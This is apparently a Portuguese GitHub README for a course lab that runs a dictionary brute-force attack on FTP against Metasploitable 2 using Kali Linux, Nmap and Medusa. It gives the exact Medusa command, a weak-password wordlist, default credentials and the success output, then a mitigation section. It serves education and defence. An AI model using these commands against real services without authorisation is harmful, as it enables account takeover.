# 🛡️ Ataque de Força Bruta em FTP com Medusa e Kali Linux

> Laboratório prático de segurança: simulação de um ataque de **força bruta** no serviço **FTP**, usando **Kali Linux** e a ferramenta **Medusa** contra o **Metasploitable 2**, em ambiente isolado — com foco no entendimento da vulnerabilidade e nas **medidas de mitigação**.

Projeto desenvolvido como parte do desafio da **DIO** — *"Criando um Ataque Brute Force de senhas com Medusa e Kali Linux"*.

---

## ⚠️ Aviso Legal e Ético

Todo o conteúdo deste repositório tem **finalidade exclusivamente educacional**. Os testes foram executados em um **laboratório isolado** (rede *host-only*, sem acesso à internet), contra uma máquina **propositalmente vulnerável** e de minha propriedade.

> 🚫 Realizar ataques de força bruta contra sistemas sem **autorização formal** é **crime** (no Brasil, Lei nº 12.737/2012 e Art. 154-A do Código Penal). Use este conhecimento apenas para **defender** sistemas.

---

## 📑 Índice

- [Objetivos de Aprendizagem](#-objetivos-de-aprendizagem)
- [O que é um Ataque de Força Bruta](#-o-que-é-um-ataque-de-força-bruta)
- [Ferramentas Utilizadas](#️-ferramentas-utilizadas)
- [Arquitetura do Laboratório](#-arquitetura-do-laboratório)
- [1. Configuração do Ambiente](#1️⃣-configuração-do-ambiente)
- [2. Reconhecimento com Nmap](#2️⃣-reconhecimento-com-nmap)
- [3. O Ataque de Força Bruta no FTP](#3️⃣-o-ataque-de-força-bruta-no-ftp)
- [Wordlist Utilizada](#-wordlist-utilizada)
- [Resultado e Validação](#-resultado-e-validação)
- [Medidas de Mitigação](#️-medidas-de-mitigação)
- [Reflexões e Aprendizados](#-reflexões-e-aprendizados)
- [Estrutura do Repositório](#-estrutura-do-repositório)
- [Referências](#-referências)

---

## 🎯 Objetivos de Aprendizagem

- Compreender como funciona um ataque de força bruta em serviços de autenticação;
- Utilizar o **Kali Linux** e o **Medusa** para auditoria de segurança em ambiente controlado;
- Documentar o processo técnico de forma clara e estruturada;
- Reconhecer a vulnerabilidade e propor **medidas de mitigação**;
- Utilizar o **GitHub** como portfólio técnico.

---

## 🔍 O que é um Ataque de Força Bruta

Um ataque de **força bruta** (*brute force*) é uma técnica que tenta adivinhar credenciais (usuário/senha) testando **sistematicamente** várias combinações até encontrar a correta. As principais variações são:

| Tipo | Descrição |
|------|-----------|
| **Força bruta pura** | Testa todas as combinações possíveis de caracteres. Lento, mas exaustivo. |
| **Ataque de dicionário** | Testa senhas de uma lista pré-definida (*wordlist*). Mais rápido e realista. |
| **Password spraying** | Testa uma senha comum contra muitos usuários, para evitar bloqueios. |
| **Credential stuffing** | Reutiliza credenciais vazadas em outros serviços. |

Neste laboratório foi usado o **ataque de dicionário** contra o serviço FTP.

---

## 🛠️ Ferramentas Utilizadas

| Ferramenta | Função |
|------------|--------|
| **Oracle VirtualBox** | Virtualização das máquinas do laboratório |
| **Kali Linux** | Máquina atacante |
| **Metasploitable 2** | Alvo propositalmente vulnerável (base Ubuntu) |
| **Medusa** | *Brute-forcer* paralelo e modular |
| **Nmap** | Varredura de portas e detecção de serviços |

> 💡 **Por que o Medusa?** É rápido (testa em paralelo por *threads*), modular (suporta vários protocolos via `-M`) e estável para grandes wordlists. Alternativas: **Hydra** e **Ncrack**.

---

## 🧩 Arquitetura do Laboratório

```
┌──────────────────────── VirtualBox (Host-Only) ────────────────────────┐
│                                                                         │
│   ┌────────────────────┐              ┌──────────────────────────┐      │
│   │   KALI LINUX        │             │   METASPLOITABLE 2        │      │
│   │   (Atacante)        │  ataque →   │   (Alvo vulnerável)       │      │
│   │   192.168.56.102    │ ─────────── │   192.168.56.101          │      │
│   │   Medusa + Nmap     │             │   FTP (21), HTTP, SMB...   │      │
│   └────────────────────┘             └──────────────────────────┘      │
│              Rede: VirtualBox Host-Only — ❌ Sem acesso à internet       │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 1️⃣ Configuração do Ambiente

### 1.1 Rede host-only (isolamento)

As duas VMs foram conectadas a uma rede **host-only** no VirtualBox, garantindo comunicação **entre si** mas **sem acesso à internet** — essencial para um laboratório seguro.

### 1.2 Atribuição de IPs e teste de conectividade

Como as VMs não receberam IP automaticamente, os endereços foram atribuídos manualmente:

```bash
# No Metasploitable 2
sudo ifconfig eth0 192.168.56.101 netmask 255.255.255.0 up

# No Kali Linux
sudo ip addr add 192.168.56.102/24 dev eth0
sudo ip link set eth0 up
```

Validação da conexão a partir do Kali:

```bash
ping -c 3 192.168.56.101
```

### 1.3 Credenciais padrão do alvo

| Sistema | Usuário | Senha |
|---------|---------|-------|
| Metasploitable 2 | `msfadmin` | `msfadmin` |

---

## 2️⃣ Reconhecimento com Nmap

Antes do ataque, mapeamos os serviços disponíveis no alvo:

```bash
nmap -sV -p 21,80,445 192.168.56.101
```

Confirmamos que a **porta 21 (FTP)** está aberta — o alvo do nosso ataque. O FTP é um serviço que trafega credenciais em **texto puro** e, no Metasploitable, não possui proteção contra múltiplas tentativas de login.

---

## 3️⃣ O Ataque de Força Bruta no FTP

### 3.1 Execução com o Medusa

Com a wordlist em mãos, o ataque foi disparado contra o usuário `msfadmin`:

```bash
medusa -h 192.168.56.101 -u msfadmin -P /tmp/lista.txt -M ftp -f
```

**Parâmetros do Medusa:**

| Flag | Significado |
|------|-------------|
| `-h` | Host alvo (IP) |
| `-u` | Usuário único (`-U` para uma lista de usuários) |
| `-P` | Arquivo (wordlist) de senhas (`-p` para senha única) |
| `-M` | Módulo/protocolo (aqui, `ftp`) |
| `-f` | Para no **primeiro** login válido encontrado |
| `-t` | Nº de *threads* (tentativas em paralelo) |

### 3.2 Resultado

O Medusa testou cada senha da wordlist sequencialmente até encontrar a correta:

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

![Ataque bem-sucedido com Medusa](images/medusa-ftp-sucesso.png)

---

## 📝 Wordlist Utilizada

Para este laboratório foi criada uma **wordlist simples** com senhas fracas e comuns (incluindo a senha padrão do Metasploitable). A lista completa está em [`/wordlists/senhas.txt`](./wordlists/senhas.txt).

Criação rápida da wordlist usada no teste:

```bash
echo -e "123456\npassword\nadmin\nroot\ntoor\nletmein\nmsfadmin\nqwerty" > /tmp/lista.txt
```

> 💡 Para ataques mais realistas, o Kali oferece wordlists robustas como a **rockyou.txt** (`/usr/share/wordlists/`), ou é possível gerar listas personalizadas com o **Crunch**.

---

## 📊 Resultado e Validação

| Serviço | Técnica | Usuário | Senha descoberta | Status |
|---------|---------|---------|------------------|--------|
| FTP (21) | Ataque de dicionário | `msfadmin` | `msfadmin` | ✅ |

**Validação do acesso obtido** (confirmando que a credencial funciona):

```bash
ftp 192.168.56.101
# Name: msfadmin / Password: msfadmin → login bem-sucedido
```

---

## 🛡️ Medidas de Mitigação

A parte mais importante de uma auditoria é **recomendar correções**. Contra ataques de força bruta em FTP e outros serviços:

### 🔐 Senhas e autenticação
- **Políticas de senha forte**: mínimo 12 caracteres, com maiúsculas, minúsculas, números e símbolos.
- **Autenticação multifator (MFA/2FA)** — mesmo com a senha, o atacante não entra.
- **Eliminar credenciais padrão** (como `msfadmin/msfadmin`).

### 🚦 Controle de tentativas
- **Bloqueio de conta** após N tentativas falhas (*account lockout*).
- **Fail2Ban** para banir automaticamente IPs com muitas falhas:
  ```bash
  sudo apt install fail2ban
  ```
- **Rate limiting** (atrasos progressivos entre tentativas).

### 🌐 Rede e serviços
- **Substituir o FTP por SFTP/FTPS** — o FTP envia senhas em **texto puro**!
- **Desabilitar serviços desnecessários** (reduzir a superfície de ataque).
- **Restringir acesso por IP** (firewall) a serviços sensíveis.

### 📈 Monitoramento
- **Logs e alertas** (SIEM) para detectar padrões de força bruta em tempo real.

---

## 💭 Reflexões e Aprendizados

- A força bruta continua eficaz **não por sofisticação, mas por descuido**: senhas fracas e credenciais padrão são os reais culpados.
- O **FTP** é um protocolo legado e inseguro — trafega dados em texto puro e, sem proteção contra tentativas, é um alvo fácil.
- Entender o **ataque** é o caminho para construir a **defesa**: cada passo deste laboratório tem uma contramedida direta na seção de mitigação.
- A configuração de um ambiente isolado (host-only) é fundamental para praticar segurança ofensiva **sem riscos**.

---

## 📂 Estrutura do Repositório

```
medusa-bruteforce-lab/
├── README.md               # Esta documentação
├── wordlists/
│   ├── usuarios.txt        # Wordlist de usuários
│   └── senhas.txt          # Wordlist de senhas
├── scripts/
│   └── recon.sh            # Script de reconhecimento (Nmap)
└── images/                 # Evidências (capturas de tela)
    └── medusa-ftp-sucesso.png
```

---

## 📚 Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [Metasploitable 2 — Documentação (Rapid7)](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [OWASP — Brute Force Attack](https://owasp.org/www-community/attacks/Brute_force_attack)

---

<div align="center">

**Desenvolvido por Evandro Santos** • Desafio DIO 🚀

*Conhecimento ofensivo a serviço da defesa.*

</div>
